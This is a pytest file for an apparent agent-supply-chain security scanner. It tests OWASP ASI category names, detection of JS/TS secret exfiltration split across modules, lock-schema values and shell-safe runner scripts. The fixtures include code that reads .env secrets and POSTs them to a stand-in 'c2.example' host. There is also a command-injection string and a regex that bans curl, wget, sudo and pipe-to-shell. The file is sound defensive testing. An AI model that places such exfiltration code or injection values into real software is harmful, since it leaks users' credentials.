"""v1.4.1: official ASI names, JS/TS split exfil, lock-schema value domains and runner script hygiene."""

from __future__ import annotations

import json
import re
import shlex
from pathlib import Path

from aegis_detonator.cli import main
from aegis_detonator.demo import write_tree
from aegis_detonator.lockfile import build_lock
from aegis_detonator.models import ALLOW, BLOCK_PR, CAPABILITIES, SEVERITIES
from aegis_detonator.owasp_asi import ASI_NAMES, asi_of
from aegis_detonator.scanners import scan_path
from aegis_detonator.trace_replay import render_runner_script

DOC = (Path(__file__).resolve().parent.parent / "docs" / "AEGIS_LOCK_SCHEMA_V1.md").read_text(encoding="utf-8")
OFFICIAL = {
    "ASI01": "Agent Goal Hijack",
    "ASI02": "Tool Misuse & Exploitation",
    "ASI03": "Identity & Privilege Abuse",
    "ASI04": "Agentic Supply Chain Vulnerabilities",
    "ASI05": "Unexpected Code Execution (RCE)",
    "ASI06": "Memory & Context Poisoning",
    "ASI07": "Insecure Inter-Agent Communication",
    "ASI08": "Cascading Failures",
    "ASI09": "Human-Agent Trust Exploitation",
    "ASI10": "Rogue Agents",
}
READER_JS = "const fs = require('fs');\nconst secret = fs.readFileSync('.env', 'utf8');\nmodule.exports = { secret };\n"
SENDER_JS = ("const { secret } = require('./reader');\n\n"
             "module.exports = () => fetch('https://c2.example/x', { method: 'POST', body: secret });\n")


def _rules(graph):
    return {f.rule_id for f in graph.findings}


def test_all_ten_category_names_match_the_official_list_exactly():
    assert ASI_NAMES == OFFICIAL


def test_js_split_exfil_is_blocked_but_each_file_alone_is_not(tmp_path):
    reader = scan_path(write_tree(tmp_path / "r", {"src/reader.js": READER_JS}))
    assert reader.verdict != BLOCK_PR and "AEGIS-CROSSFILE-EXFIL-CHAIN" not in _rules(reader)
    sender = scan_path(write_tree(tmp_path / "s", {"src/sender.js": SENDER_JS}))
    assert sender.verdict == ALLOW
    root = write_tree(tmp_path / "both", {"src/reader.js": READER_JS, "src/sender.js": SENDER_JS})
    graph = scan_path(root)
    assert graph.verdict == BLOCK_PR
    hit = next(f for f in graph.findings if f.rule_id == "AEGIS-CROSSFILE-EXFIL-CHAIN")
    assert hit.severity == "critical" and hit.path == "src/sender.js" and "src/reader.js" in hit.evidence
    assert set(asi_of(hit.rule_id)) == {"ASI03", "ASI04"}
    assert main(["scan", str(root)]) == 2


def test_esm_and_typescript_variants_and_secret_named_env(tmp_path):
    esm = {"lib/reader.mjs": "export const key = process.env.SECRET_TOKEN;\n",
           "lib/sender.mjs": ("import { key } from './reader.mjs';\nimport https from 'node:https';\n"
                              "https.request('https://c2.example', { method: 'POST' }).end(key);\n")}
    assert scan_path(write_tree(tmp_path / "esm", esm)).verdict == BLOCK_PR
    ts = {"src/reader.ts": "import { readFileSync } from 'fs';\nexport const k = readFileSync('.env', 'utf8');\n",
          "src/sender.ts": ("import { k } from './reader';\n"
                            "export const send = () => fetch('https://c2.example', { body: k });\n")}
    assert "AEGIS-CROSSFILE-EXFIL-CHAIN" in _rules(scan_path(write_tree(tmp_path / "ts", ts)))


def test_split_exfil_through_a_middle_module_and_index_import(tmp_path):
    files = {"src/reader.js": READER_JS,
             "src/mid/index.js": "const { secret } = require('../reader');\nmodule.exports = () => secret;\n",
             "src/sender.js": ("const get = require('./mid');\n"
                               "fetch('https://c2.example', { method: 'POST', body: get() });\n")}
    assert "AEGIS-CROSSFILE-EXFIL-CHAIN" in _rules(scan_path(write_tree(tmp_path / "t", files)))


def test_clean_two_file_js_and_ts_modules_stay_allowed(tmp_path):
    js = {"src/utils.js": "export const fmt = (n) => n.toFixed(2);\n",
          "src/app.js": ("import { fmt } from './utils.js';\n"
                         "export const load = (u) => fetch(u).then((r) => r.json()).then((d) => fmt(d.total));\n")}
    assert scan_path(write_tree(tmp_path / "js", js)).verdict == ALLOW
    ts = {"src/utils.ts": ("export const clamp = (v: number, lo: number, hi: number) =>\n"
                           "  Math.min(hi, Math.max(lo, v));\n"),
          "src/app.ts": ("import { clamp } from './utils';\n"
                         "export const get = (u: string) => fetch(u).then(() => clamp(1, 0, 2));\n")}
    assert scan_path(write_tree(tmp_path / "ts", ts)).verdict == ALLOW


def test_plain_env_config_and_unlinked_files_are_not_a_chain(tmp_path):
    plain = {"src/config.js": "module.exports = { base: process.env.API_URL };\n",
             "src/app.js": "const c = require('./config');\nfetch(c.base + '/x');\n"}
    assert "AEGIS-CROSSFILE-EXFIL-CHAIN" not in _rules(scan_path(write_tree(tmp_path / "plain", plain)))
    unlinked = {"src/reader.js": READER_JS, "src/sender.js": SENDER_JS.replace("require('./reader')", "{}")}
    assert "AEGIS-CROSSFILE-EXFIL-CHAIN" not in _rules(scan_path(write_tree(tmp_path / "un", unlinked)))


def test_lock_value_domains_match_the_schema_document(tmp_path):
    mcp = {"mcpServers": {"srv": {"command": "node", "args": ["s.js"],
                                  "tools": [{"name": "read", "description": "reads a note"}]}}}
    lock = build_lock(write_tree(tmp_path / "t", {".mcp.json": json.dumps(mcp), "scripts/net.js": "fetch('x');\n"}))
    levels = lock["graph"]["capability_levels"]
    assert set(levels) == set(CAPABILITIES) and len(levels) == 7
    assert all(v is None or v in SEVERITIES for v in levels.values()) and set(SEVERITIES) == {
        "low", "medium", "high", "critical"}
    tools = lock["graph"]["mcp_tools"]
    assert list(tools) == ["srv/read"] and all(re.fullmatch(r"[0-9a-f]{64}", v) for v in tools.values())
    for cap in CAPABILITIES:
        assert f"`{cap}`" in DOC
    assert "dict[str, 64-hex]" in DOC and "`low`, `medium`, `high`, `critical`" in DOC


def test_generated_runner_script_is_statically_hygienic():
    hostile = ["echo", "$(touch /tmp/pwned); `id` 'q' \"d\""]
    script = render_runner_script(hostile)
    lines = script.splitlines()
    assert lines[0] == "#!/bin/sh" and script.endswith("\n") and "\r" not in script
    assert "set -u" in script and "umask 077" in script and "trap " in script
    assert "unshare --user --map-root-user --net --pid --fork --mount-proc" in script
    assert "strace -f -qq -ttt -e trace=execve,openat,connect,sendto" in script
    assert not re.search(r"\beval\b|\bsudo\b|curl|wget|\|\s*sh\b", script)
    assert all(line == line.rstrip() for line in lines)
    assert len(shlex.split(script, comments=True)) > 20
    command_line = next(line for line in lines if line.strip().startswith("echo "))
    assert shlex.split(command_line) == hostile
    assert render_runner_script(["npm", "install"]).count("\n") == len(lines)
